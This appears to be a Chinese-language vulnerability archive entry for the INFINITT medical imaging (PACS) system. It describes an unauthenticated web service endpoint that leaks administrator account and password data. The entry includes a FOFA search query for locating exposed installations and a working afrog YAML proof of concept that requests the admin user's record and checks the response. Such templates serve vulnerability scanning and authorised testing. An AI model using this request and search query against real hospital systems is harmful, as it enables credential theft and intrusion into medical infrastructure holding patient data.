---
title: 'infinitt-getuserinfobyuserid-information-discosure: 英飞达医学影像存档与通信系统webservices接口存在信息泄露漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: infinitt
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/infinitt-getuserinfobyuserid-information-discosure.yaml
biupoc_url: https://poc.biu.life/ti/xA6eH-yIz7JAdylAGSvvG5Cw9dUraLkw7Soz6qLHRinctrvedOfKFK3uOm3ScbWELZb31pfmgeVc95fDaRXmwQQF69PSqIWAMZNzt-dP6UwjWUaTm_GfbXLCzh3kb2ljngIgUmo4xPYDi7h3KCos4RhaLxWvVzBkaQldD8IEzgDkySNygltSrWH6CdmC63qR2Vu61wox-GX08v6eWg
references:
- https://cn-sec.com/archives/3316722.html
- https://blog.csdn.net/m0_46381222/article/details/143844590
---

# infinitt-getuserinfobyuserid-information-discosure: 英飞达医学影像存档与通信系统webservices接口存在信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xA6eH-yIz7JAdylAGSvvG5Cw9dUraLkw7Soz6qLHRinctrvedOfKFK3uOm3ScbWELZb31pfmgeVc95fDaRXmwQQF69PSqIWAMZNzt-dP6UwjWUaTm_GfbXLCzh3kb2ljngIgUmo4xPYDi7h3KCos4RhaLxWvVzBkaQldD8IEzgDkySNygltSrWH6CdmC63qR2Vu61wox-GX08v6eWg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：infinitt
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

英飞达医学影像存档与通信系统在/webservices/WebUserLogin.asmx/接口处存在信息泄露漏洞，攻击者无需身份验证即可利用该漏洞获取系统后台管理员的账户密码信息，进而登录后台，导致系统安全性严重受损。fofa: "INFINITT" && (icon_hash="1474455751" || icon_hash="702238928")

## PoC

```yaml
id: infinitt-getuserinfobyuserid-information-discosure

info:
  name: 英飞达医学影像存档与通信系统webservices接口存在信息泄露漏洞
  author: zan8in
  severity: high
  veirified: true
  description: |-
    英飞达医学影像存档与通信系统在/webservices/WebUserLogin.asmx/接口处存在信息泄露漏洞，攻击者无需身份验证即可利用该漏洞获取系统后台管理员的账户密码信息，进而登录后台，导致系统安全性严重受损。
    fofa: "INFINITT" && (icon_hash="1474455751" || icon_hash="702238928")
  tags: infinitt,discosure
  created: 2024/11/18

rules:
  r0:
    request:
      method: GET
      path: /webservices/WebUserLogin.asmx/GetUserInfoByUserID?userID=admin
    expression: response.status == 200 && response.body.bcontains(b'<USERID>admin</USERID>') && response.body.bcontains(b'<NewDataSet>') && response.body.bcontains(b'<web_user_login>')
expression: r0()
```

独立文件：[`pocs/2025/2025_infinitt-getuserinfobyuserid-information-discosure-英飞达医学影像存档与通信系统webservices接口存在信息泄露漏洞.yaml`](../../pocs/2025/2025_infinitt-getuserinfobyuserid-information-discosure-英飞达医学影像存档与通信系统webservices接口存在信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/infinitt-getuserinfobyuserid-information-discosure.yaml
- https://cn-sec.com/archives/3316722.html
- https://blog.csdn.net/m0_46381222/article/details/143844590
